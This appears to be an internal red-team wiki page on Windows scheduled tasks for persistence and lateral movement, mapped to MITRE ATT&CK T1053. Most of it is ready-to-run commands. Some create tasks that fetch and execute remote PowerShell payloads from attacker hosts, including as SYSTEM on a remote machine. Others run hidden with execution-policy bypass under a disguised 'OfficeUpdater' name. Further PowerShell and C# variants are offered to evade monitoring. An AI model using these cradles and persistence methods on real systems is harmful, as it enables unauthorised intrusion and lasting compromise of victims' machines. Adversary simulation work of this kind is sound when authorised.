# Windows Scheduled Tasks

- [Overview](#WindowsScheduledTasks-Overview)
- [Tools](#WindowsScheduledTasks-Tools)
  - [Public Tools](#WindowsScheduledTasks-PublicTools)
  - [Internal Tools](#WindowsScheduledTasks-InternalTools)
- [Manually schedule tasks](#WindowsScheduledTasks-Manuallyscheduletasks)

# Overview

Scheduled tasks are defined tasks to execute a specific command or executable a specific time on Windows systems. Scheduled tasks are useful on an Adversary Simulation Exercise for both persistence and lateral movement. Most commonly, scheduled tasks are used to establish persistence by regularly executing some kind of dropper or stager to execute an implant on a compromised system.

[MITRE - ATT&CK - T1053: Scheduled Task/Job](https://attack.mitre.org/techniques/T1053/)

M[ITRE - ATT&CK - T1053.005: Scheduled Task/Job: Scheduled Tas](https://attack.mitre.org/techniques/T1053/005/)k

# Tools

## Public Tools

- [Sharp Move](https://github.com/0xthirteen/SharpMove) (.NET) can perform lateral movement using scheduled tasks

## Internal Tools

- GUERRILLA RADIO is a payload delivery framework that includes payloads that deploy persistence via scheduled tasks.

# Manually schedule tasks

Run calc every 5 minutes

```
schtasks /create /sc minute /mo 5 /tn blah /tr calc.exe
```

Mind the quotes for execution cradles

```
schtasks /create /tn "shell" /ru "NT Authority\SYSTEM" /s somewhere.remote.local /sc weekly /tr "Powershell.exe -c 'IEX (New-Object Net.WebClient).DownloadString(''http://myevilIP/Invoke-PowerShellTcpRun.ps1''')'"
```

Execute cradle when user is idle for 30 minutes (x64 arch)

```
schtasks /create /tn OfficeUpdaterC /tr "c:\windows\syswow64\WindowsPowerShell\v1.0\powershell.exe -WindowStyle hidden -NoLogo -NonInteractive -ep bypass -nop -c 'IEX ((new-object net.webclient).downloadstring(''http://192.168.95.195:8080/kBBldxiub6'''))'" /sc onidle /i 30
```

If schtasks.exe is monitored, you can use straight Powershell

```
function New-ScheduledTaskPersistence {
$TaskName = "Persistence"

$Trigger = New-ScheduledTaskTrigger
-Daily
-At 09:00
$Action = New-ScheduledTaskAction
-Execute "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
-Argument "-Sta -Nop -Window Hidden -EncodedCommand [PAYLOAD]"
-WorkingDirectory "C:\Windows\System32"

Register-ScheduledTask -TaskName $TaskName -Trigger $Trigger -Action $Action -Force
}
```

If above are monitored, C# is an option

```
ITaskService service = new TaskSchedulerClass();
service.Connect();

ITaskDefinition definition = service.NewTask(0);
definition.Settings.Enabled = true;

IActionCollection actions = definition.Actions;
IAction action = actions.Create(_TASK_ACTION_TYPE.TASK_ACTION_EXEC);
IExecAction execAction = action as IExecAction;
execAction.Path = "C:\Windows\System32\notepad.exe";

ITaskFolder folder = service.GetFolder("\");
folder.RegisterTaskDefinition("Evil", definition, 6, null, null, TASK_LOGON_NONE, null);
```